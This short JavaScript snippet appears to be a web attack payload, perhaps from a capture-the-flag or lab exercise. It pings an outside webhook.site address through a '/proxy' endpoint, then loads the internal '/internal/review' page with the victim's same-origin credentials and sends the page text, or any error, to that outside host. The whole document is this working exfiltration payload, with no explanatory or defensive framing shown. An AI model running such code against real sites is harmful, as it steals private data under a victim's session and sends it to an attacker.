fetch('/proxy?url='+encodeURIComponent('https://webhook.site/YOUR-UUID?hello=1')).catch(()=>{});
fetch('/internal/review',{credentials:'same-origin'})
 .then(r=>r.text())
 .then(t=>fetch('/proxy?url='+encodeURIComponent('https://webhook.site/YOUR-UUID?d='+encodeURIComponent(t))))
 .catch(e=>fetch('/proxy?url='+encodeURIComponent('https://webhook.site/YOUR-UUID?err='+encodeURIComponent(String(e)))));
